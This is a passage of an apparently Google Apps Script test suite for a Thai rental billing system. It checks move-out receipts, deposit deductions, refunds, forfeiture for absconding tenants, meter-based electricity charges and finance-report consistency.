    [draft(tA, { lines: [{ key: 'custom', label: 'ค่าซ่อม', satang: 30000 }] }).data.receipt.id === roA.id, readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RO').length], [true, 1]);
  const ed2 = draft(tA, { lines: [{ key: 'clean_0', label: 'ค่าทำความสะอาด', satang: 50000 }, { key: 'asset_1', label: 'ทรัพย์สินเสียหาย: แอร์', satang: 200000 }, { key: 'discount', label: 'ส่วนลด', satang: -190000 }], expectUpdatedAt: roOf(roA.id).updatedAt });
  check('แก้ร่างพร้อม expectUpdatedAt ล่าสุดได้ · เก่า = ปฏิเสธ', [ed2.ok, draft(tA, { lines: [], expectUpdatedAt: '1999-01-01' }).ok], [true, false]);
  check('ร่างไม่ลงรายรับ · movein.* ปฏิเสธ RO ทุกทาง (สร้าง/แก้/ยืนยัน/ยกเลิก)',
    [readRows_(SHEETS.FINANCE).filter(f => f.kind === 'รายรับอื่น ๆ').length,
      as('movein.draft.save', { record: { tenancyId: tA, kind: 'RO', lines: [{ key: 'custom', label: 'x', satang: 100 }] } }).ok,
      as('movein.draft.save', { record: { id: roA.id, lines: [{ key: 'custom', label: 'x', satang: 100 }] }, expectUpdatedAt: roOf(roA.id).updatedAt }).ok,
      as('movein.confirm', { id: roA.id, payDate: TODAY, channel: 'เงินสด', expectUpdatedAt: roOf(roA.id).updatedAt }).ok, as('movein.cancel', { id: roA.id, reason: 'ทดสอบ' }).ok, roOf(roA.id).status],
    [0, false, false, false, false, 'รอชำระ']);
  const lsEd = ed('movein.list', { tenancyId: tA, kind: 'RO' }), lsAd = as('movein.list', { tenancyId: tA, kind: 'RO' });
  check('movein.list: ผู้แก้ไขเห็นแถว RO แต่ไม่เห็นยอด/รายการ/ผู้เช่า/meta · ผู้ดูแลเห็นครบ',
    [lsEd.data.receipts.length, lsEd.data.receipts[0].lines.length, lsEd.data.receipts[0].payer, JSON.stringify(lsEd.data.receipts[0].meta), lsEd.data.receipts[0].amountSatang, lsAd.data.receipts[0].lines.length, lsAd.data.receipts[0].meta.fromDepositSatang], [1, 0, '', '{}', 0, 3, 60000]);

  // หักบิลเพิ่มหลังร่าง → ยืนยันคิดใหม่จากข้อมูลล่าสุด
  const iA2 = mkInv(tA, '411', nameA, 50000, '2026-10');
  check('หักบิลเพิ่มหลังมีร่างได้ (เหลือเงินประกัน 150000)', [dd(iA2.id, 50000).ok, as('moveout.get', { tenancyId: tA }).data.availSatang], [true, 150000]);
  check('ยืนยัน: ไม่ส่งช่องทาง/ไม่มียอดเรียกเก็บเพิ่ม ผ่านได้ · วันที่อนาคต → ปฏิเสธ (ช่องทางตรวจเฉพาะเมื่อมียอดต้องรับเงิน)',
    [as('moveout.confirm', { id: roA.id, payDate: '2999-01-01' }).ok, roOf(roA.id).status], [false, 'รอชำระ']);
  const cfA = as('moveout.confirm', { id: roA.id, payDate: TODAY });
  const rA = cfA.ok ? cfA.data.receipt : {}, mA2 = rA.meta || {};
  check('ยืนยัน RO: เลข RO<เดือน>000001 · ออกแล้ว · คำนวณใหม่ (หัก 60000 คืน 90000 เพราะหักบิลเพิ่มแล้ว) · จบการเข้าพัก (ย้ายออกวันนี้) · roId',
    [cfA.ok, rA.docNo, rA.status, mA2.fromDepositSatang, mA2.refundSatang, mA2.deductedSatang, mA2.financeIds.length, cfA.data.ended, findRow_(SHEETS.TENANCIES, tA).status, findRow_(SHEETS.TENANCIES, tA).roId, findRow_(SHEETS.TENANCIES, tA).endReason, findRow_(SHEETS.TENANCIES, tA).moveOutDate],
    [true, 'RO' + TMK + '000001', 'ออกแล้ว', 60000, 90000, 150000, 1, true, 'ended', roA.id, 'ย้ายออก', TODAY]);
  const fA = finByNote(/^RO\d{12} ห้อง 411/);
  check('รายรับของ RO: 1 แถว รายรับอื่น ๆ 600 บาท ช่องทาง หักเงินประกัน · รหัสอยู่ใน meta.financeIds · ส่วนที่คืนไม่ลงรายรับ-รายจ่าย',
    [fA.length, fA[0] && fA[0].kind, fA[0] && fA[0].flow, fA[0] && Number(fA[0].amount), fA[0] && fA[0].channel, mA2.financeIds[0] === (fA[0] && fA[0].id), readRows_(SHEETS.FINANCE).filter(f => f.flow === 'รายจ่าย').length],
    [1, 'รายรับอื่น ๆ', 'รายรับ', 600, 'หักเงินประกัน', true, 0]);
  check('Finance ที่ผูกกับ RO แก้/ลบจากหน้ารายรับ-รายจ่ายไม่ได้', [as('finance.delete', { id: mA2.financeIds[0] }).ok, /ผูกกับใบย้ายออก/.test(as('finance.delete', { id: mA2.financeIds[0] }).error || ''), billPayFinanceLinks_()[mA2.financeIds[0]]], [false, true, rA.docNo]);
  check('หลังออก RO: หักบิลเพิ่มไม่ได้ · ยกเลิก RC หักเงินประกันไม่ได้ · ยืนยัน/แก้ร่างซ้ำไม่ได้ · ออกเลขซ้ำไม่เกิดขึ้น',
    [dd(iA1.id, 100).ok, as('billPay.cancel', { id: d1b.data.payment.id, reason: 'ทดสอบ' }).ok, as('moveout.confirm', { id: roA.id, payDate: TODAY }).ok, draft(tA).ok], [false, false, false, false]);
  // 5: เอกสาร RO + รายงาน
  const docA = as('movein.doc', { ids: [roA.id] }), dA = docA.ok ? docA.data.receipts[0] : {};
  check('2e-5: movein.doc RO: ชื่อ "ใบเสร็จรับเงิน (ย้ายออก)" · roInfo สรุปเงินประกัน (หัก/คืน) · ไม่มี QR · ผู้ไม่ใช่ ADMIN ไม่เห็น',
    [docA.ok, dA.title, dA.roInfo && dA.roInfo.fromDepositSatang, dA.roInfo && dA.roInfo.refundSatang, dA.roInfo && dA.roInfo.deductedSatang, dA.pay, ed('movein.doc', { ids: [roA.id] }).data.receipts.length],
    [true, 'ใบเสร็จรับเงิน (ย้ายออก)', 60000, 90000, 150000, null, 0]);
  const rcash = as('billReport.cash', { month: TMK.slice(0, 4) + '-' + TMK.slice(4) }).data;
  check('2e-5: รายงานเงินสด: บล็อก "ย้ายออก" มี RO 1 ใบ · เงินประกัน หัก/ยึด/ยังถืออยู่ · ยอดหักเงินประกันไม่รวมเงินสด',
    [rcash.moveOuts.items.length, rcash.moveOuts.items[0] && rcash.moveOuts.items[0].fromDeposit, rcash.moveOuts.items[0] && rcash.moveOuts.items[0].refund, rcash.depositSummary.deductedRo, rcash.depositSummary.deductedBills, rcash.depositSummary.stillHeld >= 90000],
    [1, 60000, 90000, 60000, 150000, true]);
  const rtax = as('billReport.tax', { year: TMK.slice(0, 4) }).data;
  check('2e-5: รายงานภาษี: ยอด RO ไม่นับเข้าเกณฑ์ VAT แต่แสดงในกลุ่ม "ไม่นับ" (byPrefix.RO)', [rtax.horgaExcluded.byPrefix.RO, rtax.vat.counted], [rA.amountSatang, 0]);

  // คืนเงินประกัน
  const rf = d => as('moveout.refund', Object.assign({ id: roA.id, date: TODAY, channel: 'โอน', note: 'โอนคืนแล้ว' }, d || {}));
  check('บันทึกคืนเงินประกัน: วันอนาคต/ช่องทางผิด → ปฏิเสธ · ถูกต้อง → เก็บใน meta.refund (ไม่ลง Finance)',
    [rf({ date: '2999-01-01' }).ok, rf({ channel: 'บัตร' }).ok, rf({ date: 'x' }).ok, (() => { const n = readRows_(SHEETS.FINANCE).length; const r = rf(); return [r.ok, r.data.receipt.meta.refund.channel, r.data.receipt.meta.refund.note, readRows_(SHEETS.FINANCE).length === n]; })()],
    [false, false, false, [true, 'โอน', 'โอนคืนแล้ว', true]]);
  check('มีบันทึกคืนเงินแล้ว ยกเลิก RO ไม่ได้ · ล้างบันทึกแล้วยกเลิกได้', [as('moveout.cancel', { id: roA.id, reason: 'ทดสอบยกเลิก' }).ok, rf({ clear: true }).ok, metaOf(roA.id).refund, rf({ clear: true }).ok], [false, true, null, false]);
  check('ยกเลิก RO: เหตุผลสั้น → ปฏิเสธ', as('moveout.cancel', { id: roA.id, reason: 'ab' }).ok, false);
  const ccA = as('moveout.cancel', { id: roA.id, reason: 'ทดสอบยกเลิก' });
  check('ยกเลิก RO: สถานะยกเลิก เลขคงอยู่ · รายรับของใบถูกลบ · การเข้าพักกลับเป็นใช้งาน ล้างวันย้ายออก/roId · RC หักเงินประกันไม่ถูกแตะ',
    [ccA.ok, roOf(roA.id).status, roOf(roA.id).docNo, finByNote(/^RO\d{12} ห้อง 411/).length, findRow_(SHEETS.TENANCIES, tA).status, findRow_(SHEETS.TENANCIES, tA).moveOutDate, findRow_(SHEETS.TENANCIES, tA).roId, findRow_(SHEETS.TENANCIES, tA).endReason,
      readRows_(SHEETS.BILL_PAYMENTS).filter(p => p.channel === 'หักเงินประกัน' && p.status === 'ยืนยันแล้ว').length, ccA.data.reopened],
    [true, 'ยกเลิก', rA.docNo, 0, 'active', '', '', '', 2, true]);
  check('ยกเลิกซ้ำไม่ได้ · RC หักเงินประกันยกเลิกได้อีกครั้ง (RO ยกเลิกแล้ว) · ใบที่ยกเลิกไม่ใช่ "ใบที่ใช้งาน" → ร่างใหม่ได้',
    [as('moveout.cancel', { id: roA.id, reason: 'ทดสอบยกเลิก' }).ok, as('billPay.cancel', { id: d1b.data.payment.id, reason: 'ทดสอบ' }).ok, draft(tA).ok], [false, true, true]);
  const roA2id = readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RO' && r.status === 'รอชำระ')[0].id;
  const cfA2 = as('moveout.confirm', { id: roA2id, payDate: TODAY });
  check('ออก RO ใหม่หลังยกเลิก: เลขต่อจากเดิม (…000002 ไม่ใช้เลขซ้ำ) · ร่างว่างยอด 0 ออกได้ · รายรับไม่มี (หักเงินประกัน 0)',
    [cfA2.ok, cfA2.data.receipt.docNo, cfA2.data.receipt.amountSatang, finByNote(/^RO\d{12} ห้อง 411/).length], [true, 'RO' + TMK + '000002', 0, 0]);
  const hwRO = props.getProperty('BILL_RO_HW_' + TMK);
  check('high-water RO ขยับเป็น 2', hwRO, '2');

  // ================= B: ผู้เช่าหนี ห้อง 311 (+ เลข Horga) =================
  setSetting_('bill_ro_horga_last', 'RO' + TMK + '000007');
  const nameB = 'ผู้เช่าบี หนี';
  const tB = mkTn('311', nameB);
  mkRd(tB, 200000);
  const iB = mkInv(tB, '311', nameB, 100000);
  const bd = (extra) => draft(tB, Object.assign({ mode: 'abscond', lines: [{ key: 'custom', label: 'ค่าซ่อมแซม', satang: 30000 }] }, extra || {}));
  const bA = bd();
  check('หนี: ไม่ส่งยอดยึด = ยึดที่เหลือทั้งหมด 170000 · คืน 0', [bA.ok, bA.data.receipt.meta.forfeitSatang, bA.data.receipt.meta.refundSatang, bA.data.receipt.meta.fromDepositSatang], [true, 170000, 0, 30000]);
  check('หนี: ส่งยอดยึด 50000 → ยึด 50000 คืน 120000 · เกินที่เหลือ → ถูกตัด 170000', [bd({ forfeitSatang: 50000 }).data.receipt.meta.refundSatang, bd({ forfeitSatang: 999999999 }).data.receipt.meta.forfeitSatang, bd({ forfeitSatang: -1 }).ok, bd({ forfeitSatang: 'abc' }).ok], [120000, 170000, false, false]);
  bd({ forfeitSatang: 50000 });
  const cfB = as('moveout.confirm', { id: bA.data.receipt.id, payDate: TODAY });
  const fB = finByNote(/311/).filter(f => /^(RO|ยึด)/.test(String(f.note)));
  check('ยืนยัน RO ผู้เช่าหนี: เลขต่อจาก Horga (…000008) · เหตุผลจบ "หนี" · รายรับ 2 แถว (หัก 300 + ยึด 500) รายรับอื่น ๆ หักเงินประกัน · บิลที่ค้างยังค้างอยู่ของผู้เช่า',
    [cfB.ok, cfB.data.receipt.docNo, findRow_(SHEETS.TENANCIES, tB).endReason, findRow_(SHEETS.TENANCIES, tB).status, fB.length, fB.map(f => Number(f.amount)).sort((a, b) => a - b), fB.every(f => f.kind === 'รายรับอื่น ๆ' && f.channel === 'หักเงินประกัน'),
      billPayOpenInvoices_('311', readRows_(SHEETS.BILL_INVOICES), readRows_(SHEETS.BILL_PAYMENTS), { name: nameB, tenancyId: tB })[0].remaining],
    [true, 'RO' + TMK + '000008', 'หนี', 'ended', 2, [300, 500], true, 100000]);
  check('ยึดคิดตามที่ส่งล่าสุดของร่าง (50000 → ยึด 500 บาท) · meta เก็บยอดครบ', [cfB.data.receipt.meta.forfeitSatang, cfB.data.receipt.meta.refundSatang, cfB.data.receipt.meta.mode], [50000, 120000, 'abscond']);
  check('ยกเลิก RO ผู้เช่าหนี: รายรับ 2 แถวหาย · เปิดการเข้าพักกลับ · ห้องมีผู้เช่าใหม่แล้ว = ยกเลิกไม่ได้',
    [(() => { mkTn('311', 'ผู้เช่าใหม่ 311', { moveInDate: tenAddDays_(TODAY, 1), contractStart: tenAddDays_(TODAY, 1) }); return as('moveout.cancel', { id: cfB.data.receipt.id, reason: 'ทดสอบยกเลิก' }); })().ok, roOf(cfB.data.receipt.id).status, finByNote(/311/).filter(f => /^(RO|ยึด)/.test(String(f.note))).length],
    [false, 'ออกแล้ว', 2]);

  // ================= C: เรียกเก็บเพิ่ม (ห้อง 511 ปกติ / 111 หนี) =================
  const nameC = 'ผู้เช่าซี เกินประกัน';
  const tC = mkTn('511', nameC);
  mkRd(tC, 100000);
  const cNorm = draft(tC, { lines: [{ key: 'custom', label: 'ค่าซ่อม', satang: 150000 }] });
  check('ปกติ ยอดเกินเงินประกัน: หัก 100000 · เรียกเก็บเพิ่ม 50000 · คืน 0', [cNorm.ok, cNorm.data.receipt.meta.fromDepositSatang, cNorm.data.receipt.meta.extraDueSatang, cNorm.data.receipt.meta.refundSatang], [true, 100000, 50000, 0]);
  check('ยืนยันโดยไม่ระบุช่องทาง/ช่องทางโอนไม่มีบัญชี → ปฏิเสธ · ไม่มีเลข/รายรับค้าง', [as('moveout.confirm', { id: cNorm.data.receipt.id, payDate: TODAY }).ok, as('moveout.confirm', { id: cNorm.data.receipt.id, payDate: TODAY, channel: 'โอน' }).ok, roOf(cNorm.data.receipt.id).status, roOf(cNorm.data.receipt.id).docNo, finByNote(/511/).length], [false, false, 'รอชำระ', '', 0]);
  const cfC = as('moveout.confirm', { id: cNorm.data.receipt.id, payDate: TODAY, channel: 'เงินสด' });
  const fC = finByNote(/^RO\d{12} ห้อง 511/);
  check('ยืนยันพร้อมรับเงินสดส่วนเกิน: รายรับ 2 แถว = หักเงินประกัน 1000 + เงินสด 500 · extraPaid',
    [cfC.ok, fC.length, fC.map(f => f.channel + ':' + Number(f.amount)).sort(), cfC.data.receipt.meta.extraPaid, cfC.data.receipt.channel], [true, 2, ['หักเงินประกัน:1000', 'เงินสด:500'], true, 'เงินสด']);
  const nameD = 'ผู้เช่าดี หนีค้าง';
  const tD = mkTn('111', nameD);
  mkRd(tD, 100000);
  const dAb = draft(tD, { mode: 'abscond', lines: [{ key: 'custom', label: 'ค่าซ่อม', satang: 150000 }] });
  const cfD = as('moveout.confirm', { id: dAb.data.receipt.id, payDate: TODAY });
  const fD = finByNote(/^RO\d{12} ห้อง 111/);
  check('หนี ยอดเกินเงินประกัน ไม่รับเงินตอนนี้: ออกได้ · รายรับแถวเดียว (หักเงินประกัน 1000) ไม่มีแถวส่วนเกิน · extraDue 50000 ค้างบนใบ · ไม่ใช่รายรับ',
    [cfD.ok, fD.length, fD.length && Number(fD[0].amount), cfD.data.receipt.meta.extraDueSatang, cfD.data.receipt.meta.extraPaid, cfD.data.receipt.meta.forfeitSatang], [true, 1, 1000, 50000, false, 0]);

  // ================= E: วันที่ย้ายออกล่วงหน้า · เงินประกันจากสัญญา (Horga) =================
  const nameE = 'ผู้เช่าอี ล่วงหน้า';
  const tE = mkTn('211', nameE, { depositSatang: 80000 });
  const gE = as('moveout.get', { tenancyId: tE });
  check('ไม่มี RD: เงินประกัน = ที่เก็บในสัญญา (ที่มา tenancy) 80000', [gE.data.deposit.source, gE.data.deposit.satang, gE.data.availSatang], ['tenancy', 80000, 80000]);
  const future = tenAddDays_(TODAY, 10);
  const eD = draft(tE, { moveOutDate: future, lines: [{ key: 'clean_0', label: 'ค่าทำความสะอาด', satang: 50000 }] });
  const cfE = as('moveout.confirm', { id: eD.data.receipt.id, payDate: TODAY });
  const tnE = findRow_(SHEETS.TENANCIES, tE);
  check('2e-fix1: วันย้ายออกอยู่ในอนาคต → ออกใบ RO ไม่ได้ (ข้อความไทย) · ร่างยังบันทึกได้ · การเข้าพักไม่เปลี่ยน · ไม่มีรายรับ/เลขเอกสาร',
    [cfE.ok, /ออกใบย้ายออกได้ตั้งแต่วันย้ายออก/.test(cfE.error || ''), eD.data.receipt.status, tnE.status, tnE.moveOutDate, tnE.roId, finByNote(/^RO\d{12} ห้อง 211/).length, readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.id === eD.data.receipt.id)[0].docNo], [false, true, 'รอชำระ', 'active', '', '', 0, '']);
  check('ห้องที่ยังไม่ถึงวันย้ายออก: ยกเลิกร่างได้', [as('moveout.cancel', { id: eD.data.receipt.id }).ok, findRow_(SHEETS.TENANCIES, tE).status], [true, 'active']);
  check('ยกเลิกร่าง (ยังไม่ออกเลข) ไม่ต้องใส่เหตุผล', [(() => { const d = draft(tE); return as('moveout.cancel', { id: d.data.receipt.id }).ok; })(), readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RO' && r.tenancyId === tE).map(r => r.status).join(',')], [true, 'ยกเลิก,ยกเลิก']);

  // ================= F: ค่าไฟตอนย้ายออก =================
  insertRow_(SHEETS.BILL_ROOMS, { room: '211', rentRoom: 3000, rentFurniture: 0, elecMethod: 'คิดตามจริง', elecRate: 8, elecParams: '{}', waterMethod: '', waterRate: '' });
  const mt = (id, type, month, value, readAt) => insertRow_(SHEETS.BILL_METERS, { id: id, room: '211', kind: 'ไฟ', month: month, type: type, value: value, readAt: readAt, status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-10-01T00:00:00.000Z' });
  mt('MT-s', 'ตั้งต้น', '2026-10', 1000, '2026-10-01');
  const gE2 = as('moveout.get', { tenancyId: tE, moveOutDate: TODAY });
  check('moveout.get: จุดเริ่มนับมิเตอร์ไฟ = ตั้งต้น 1000 · ไม่มีมิเตอร์น้ำ', [gE2.data.meters.elec.value, gE2.data.meters.elec.type, gE2.data.meters.water, gE2.data.meters.hasWater], [1000, 'ตั้งต้น', null, false]);
  const eE = draft(tE, { meterElecAfter: 1050, lines: [{ key: 'clean_0', label: 'ค่าทำความสะอาด', satang: 50000 }] });
  const mE = eE.ok ? eE.data.receipt.meta : {};
  check('ค่าไฟ: 50 หน่วย × 8 บาท = 400 บาท (ตัวคิดเดียวกับบิล) · บรรทัด elec มาก่อน · meta เก็บ ก่อน/หลัง/หน่วย · ยอดรวม 90000',
    [eE.ok, eE.data.receipt.lines[0].key, eE.data.receipt.lines[0].satang, /1000 → 1050/.test(eE.data.receipt.lines[0].label), mE.elec.before, mE.elec.after, mE.elec.units, /8\.00/.test(mE.elec.rateNote), eE.data.receipt.amountSatang], [true, 'elec', 40000, true, 1000, 1050, 50, true, 90000]);
  const eO = draft(tE, { meterElecAfter: 1050, elecSatang: 12300 });
  check('กรอกยอดค่าไฟเอง (override) ใช้ยอดนั้น · meta.override', [eO.data.receipt.lines[0].satang, eO.data.receipt.meta.elec.override], [12300, true]);
  check('ค่าไฟ: เลขหลังน้อยกว่าเลขเริ่ม → ปฏิเสธ (ให้กรอกเอง) · เลขหลังเท่าเดิม = 0 หน่วย ไม่มีบรรทัด · ยอดเองติดลบ/ทศนิยม → ปฏิเสธ',
    [draft(tE, { meterElecAfter: 900 }).ok, draft(tE, { meterElecAfter: 1000 }).data.receipt.lines.length, draft(tE, { elecSatang: -1 }).ok, draft(tE, { elecSatang: 1.5 }).ok, draft(tE, { meterElecAfter: 900, elecSatang: 5000 }).ok], [false, 0, false, false, true]);
  check('เลขที่เป็นเลขตั้งต้นล่าสุดก่อนวัน: จุดที่ readAt หลังวันย้ายออกไม่ถูกนับ · ประจำเดือนที่ใหม่กว่าถูกใช้',
    [(() => { mt('MT-late', 'ประจำเดือน', '2026-12', 1200, tenAddDays_(TODAY, 5)); return moveOutMeterStart_('211', 'ไฟ', TODAY).value; })(), (() => { mt('MT-m', 'ประจำเดือน', '2026-11', 1100, tenAddDays_(TODAY, -3)); return moveOutMeterStart_('211', 'ไฟ', TODAY).value; })()], [1000, 1100]);
  const gE3 = as('moveout.get', { tenancyId: tE, moveOutDate: TODAY });
  check('คำเตือน: มีเลขประจำเดือนของเดือนย้ายออกที่อ่านหลังวันย้ายออก', [TM === '2026-12' ? gE3.data.warnings.length : -1, gE3.data.warnings.length >= 0], TM === '2026-12' ? [1, true] : [-1, true]);
  check('ห้องที่ไม่ได้ตั้งวิธีคิดค่าไฟ → คำนวณเองไม่ได้ (ต้องกรอกยอดเอง) · กรอกยอดเองผ่าน', (() => { const nameG = 'ผู้เช่าจี'; const tG = mkTn('312', nameG, { moveInDate: '2026-12-03', contractStart: '2026-12-03' }); insertRow_(SHEETS.BILL_METERS, { id: 'MT-g', room: '312', kind: 'ไฟ', month: '2026-12', type: 'ตั้งต้น', value: 10, readAt: '2026-12-03', status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-12-03T00:00:00.000Z' }); return [draft(tG, { meterElecAfter: 20 }).ok, draft(tG, { meterElecAfter: 20, elecSatang: 2000 }).ok]; })(), [false, true]);

  // ================= 2e-review: ข้อตรวจภาพรวม =================
  // (2) หนีค้าง: ใบ/รายงานบอกว่ายังไม่ได้รับส่วนที่เกิน
  const docD = as('movein.doc', { ids: [cfD.data.receipt.id] }).data.receipts[0] || {};
  const rcD = as('billReport.cash', { month: TODAY.slice(0, 7) }).data.moveOuts.items.filter(x => x.docNo === cfD.data.receipt.docNo)[0] || {};
  check('2e-fix2: RO หนีที่ยังไม่ได้รับส่วนเกิน: roInfo.extraPaid=false extraDue 50000 · รายงานย้ายออกมี extraPaid=false · ถ้าไม่หนี (รับแล้ว) extraPaid=true',
    [docD.roInfo.extraPaid, docD.roInfo.extraDueSatang, docD.roInfo.fromDepositSatang, rcD.extraPaid, rcD.extraDue], [false, 50000, 100000, false, 50000]);
  // (4) เงินประกัน "ยังถือ" ในรายงาน = กฎเดียวกับ moveout.get (การเข้าพักที่ไม่มี RD ใช้เงินประกันในสัญญา)
  const heldNow = () => as('billReport.cash', { month: TODAY.slice(0, 7) }).data.depositSummary.stillHeld;
  const held0 = heldNow();
  const t4 = mkTn('112', 'ผู้เช่าไม่มี RD', { depositSatang: 50000 });
  const g4 = as('moveout.get', { tenancyId: t4 });
  check('2e-fix4: การเข้าพักไม่มี RD: รายงาน "ยังถือไว้" เพิ่มเท่ากับเงินประกันในสัญญา = moveout.get (50000)', [g4.data.deposit.satang, heldNow() - held0], [50000, 50000]);
  const t4b = mkTn('114', 'ผู้เช่ามี RD', { depositSatang: 99999 });
  mkRd(t4b, 70000);
  check('2e-fix4: การเข้าพักที่มี RD ใช้ยอด RD (70000) ไม่นับเงินประกันในสัญญาซ้ำ', [as('moveout.get', { tenancyId: t4b }).data.deposit.satang, heldNow() - held0], [70000, 120000]);
  // (6) หักบิลค้างของผู้เช่าที่จบการเข้าพักแล้ว (ยังไม่มี RO ที่ออก)
  const t6 = mkTn('115', 'ผู้เช่าออกแล้วบิลค้าง');
  mkRd(t6, 100000);
  mkInv(t6, '115', 'ผู้เช่าออกแล้วบิลค้าง', 30000, '2026-11');
  const inv6 = readRows_(SHEETS.BILL_INVOICES).filter(r => r.tenancyId === t6)[0];
  check('2e-fix6: จบการเข้าพักแล้ว (ย้อนหลัง) ยังหักบิลค้างจากเงินประกันได้ถ้ายังไม่มี RO ที่ออก',
    [as('tenancy.end', { id: t6, moveOutDate: TODAY, reason: 'ทดสอบ' }).ok, findRow_(SHEETS.TENANCIES, t6).status, as('moveout.deduct', { tenancyId: t6, invoiceId: inv6.id, satang: 30000 }).ok], [true, 'ended', true]);
  // (5) แก้วันย้ายออกไม่ได้เมื่อมี RO ที่ออกแล้ว · (7) แถวรายรับของ RO ถูกแก้ → เตือน
  const t5 = mkTn('216', 'ผู้เช่าห้าเจ็ด');
  mkRd(t5, 100000);
  const d5 = draft(t5, { lines: [{ key: 'custom', label: 'ค่าซ่อม', satang: 20000 }] });
  const c5 = as('moveout.confirm', { id: d5.data.receipt.id, payDate: TODAY });
  const tn5 = findRow_(SHEETS.TENANCIES, t5);
  updateRow_(SHEETS.TENANCIES, tn5._row, Object.assign({}, tn5, { status: 'active' }));          // จำลองสถานะผิดปกติ: ใบออกแล้วแต่การเข้าพักยังใช้งาน
  check('2e-fix5: มี RO ที่ออกแล้ว → tenancy.end (วันนี้/อดีต/ล่วงหน้า/ล้างแผน) ถูกปฏิเสธทั้งหมด',
    [as('tenancy.end', { id: t5, moveOutDate: TODAY }).ok, as('tenancy.end', { id: t5, moveOutDate: tenAddDays_(TODAY, 5) }).ok, as('tenancy.end', { id: t5, clear: true }).ok, /ออกใบย้ายออก/.test(as('tenancy.end', { id: t5, moveOutDate: TODAY }).error || '')], [false, false, false, true]);
  updateRow_(SHEETS.TENANCIES, findRow_(SHEETS.TENANCIES, t5)._row, Object.assign({}, findRow_(SHEETS.TENANCIES, t5), { status: 'ended' }));
  const drift = () => billPayFinanceDriftCalc_(readRows_(SHEETS.BILL_PAYMENTS), readRows_(SHEETS.FINANCE), readRows_(SHEETS.MOVEIN_RECEIPTS), []).filter(x => x.docNo === c5.data.receipt.docNo);
  const f5 = readRows_(SHEETS.FINANCE).filter(f => String(f.note || '').indexOf(c5.data.receipt.docNo) === 0)[0];
  check('2e-fix7: แถวรายรับ RO ตรงกับใบ → ไม่เตือน', drift().length, 0);
  updateRow_(SHEETS.FINANCE, f5._row, Object.assign({}, f5, { amount: Number(f5.amount) + 1 }));
  check('2e-fix7: แก้ยอดแถวรายรับของ RO → เตือน changed', drift().map(x => x.issue), ['changed']);
  updateRow_(SHEETS.FINANCE, f5._row, Object.assign({}, f5, { date: '2020-01-01' }));
  check('2e-fix7: แก้วันที่แถวรายรับของ RO → เตือน changed', drift().map(x => x.issue), ['changed']);
  updateRow_(SHEETS.FINANCE, f5._row, f5);
  check('2e-fix7: คืนค่าเดิม → ไม่เตือน', drift().length, 0);

  // ================= 2e-fixA: วันย้ายออกล่วงหน้า → จบอัตโนมัติ → ออกใบได้ =================
  const tA1 = mkTn('214', 'ผู้เช่าวางแผนย้าย');
  mkRd(tA1, 100000);
  const planned = tenAddDays_(TODAY, 4);
  check('2e-fixA: แจ้งย้ายล่วงหน้า · บันทึกร่าง RO (วันย้ายออก = วันที่แจ้ง)', [as('tenancy.end', { id: tA1, moveOutDate: planned, reason: 'วางแผน' }).ok, draft(tA1, { moveOutDate: planned, lines: [{ key: 'custom', label: 'ค่าซ่อม', satang: 20000 }] }).ok], [true, true]);
  const rA1 = readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RO' && r.tenancyId === tA1)[0];
  const tr1 = findRow_(SHEETS.TENANCIES, tA1);
  updateRow_(SHEETS.TENANCIES, tr1._row, Object.assign({}, tr1, { moveOutDate: tenAddDays_(TODAY, -1) }));          // จำลอง: เวลาผ่านไปถึงวันย้ายออก
  tenancyAutoEnd_();
  check('2e-fixA: ถึงวันย้ายออก → จบอัตโนมัติ · ร่าง RO ไม่ถูกยกเลิก (ยังรอชำระ)', [findRow_(SHEETS.TENANCIES, tA1).status, findRow_(SHEETS.MOVEIN_RECEIPTS, rA1.id).status], ['ended', 'รอชำระ']);
  const gA1 = as('moveout.get', { tenancyId: tA1, moveOutDate: '2020-01-01' });
  check('2e-fixA: moveout.get ของที่จบแล้ว: วันย้ายออกล็อกตามการเข้าพัก · มีคำเตือนยังไม่สรุปเงินประกัน', [gA1.data.moveOutDate, gA1.data.warnings.some(w => /ยังไม่สรุปเงินประกัน/.test(w)), gA1.data.tenancy.status], [tenAddDays_(TODAY, -1), true, 'ended']);
  check('2e-fixA: แก้ร่างของที่จบแล้ว: วันย้ายออกต่างจากการเข้าพัก → ปฏิเสธ · ไม่ส่งวัน/ส่งตรง → ได้',
    [draft(tA1, { moveOutDate: TODAY }).ok, draft(tA1, { moveOutDate: tenAddDays_(TODAY, -1), lines: [{ key: 'custom', label: 'ค่าซ่อม', satang: 20000 }] }).ok, as('moveout.draft.save', { tenancyId: tA1, mode: 'normal', lines: [{ key: 'custom', label: 'ค่าซ่อม', satang: 20000 }] }).ok], [false, true, true]);
  const lstA = as('tenant.list', { scope: 'former' }).data.rows.filter(r => r.tenancyId === tA1)[0] || {};
  check('2e-fixA: รายชื่อผู้เช่าเก่า: ป้าย depositPending = true', lstA.depositPending, true);
  const cA1 = as('moveout.confirm', { id: rA1.id, payDate: TODAY });
  const tnA1 = findRow_(SHEETS.TENANCIES, tA1);
  check('2e-fixA: ยืนยัน RO ของที่จบแล้ว: ออกเลข · ไม่จบซ้ำ (วันย้ายออกเดิม) · ผูก roId · หักเงินประกัน 200 · ป้ายหายไป',
    [cA1.ok, /^RO/.test(cA1.ok ? cA1.data.receipt.docNo : ''), tnA1.status, tnA1.moveOutDate, tnA1.roId === rA1.id, tnA1.endReason !== '', finByNote(/^RO\d{12} ห้อง 214/).length, as('tenant.list', { scope: 'former' }).data.rows.filter(r => r.tenancyId === tA1)[0].depositPending], [true, true, 'ended', tenAddDays_(TODAY, -1), true, true, 1, false]);
  const ccA1 = as('moveout.cancel', { id: rA1.id, reason: 'ทดสอบยกเลิก' });
  const tnA2 = findRow_(SHEETS.TENANCIES, tA1);
  check('2e-fixA: ยกเลิก RO ของที่จบก่อนออกใบ: การเข้าพักยังจบ (ไม่เปิดใหม่) · เก็บวันย้ายออก/เหตุผล · ล้าง roId · รายรับของใบถูกลบ',
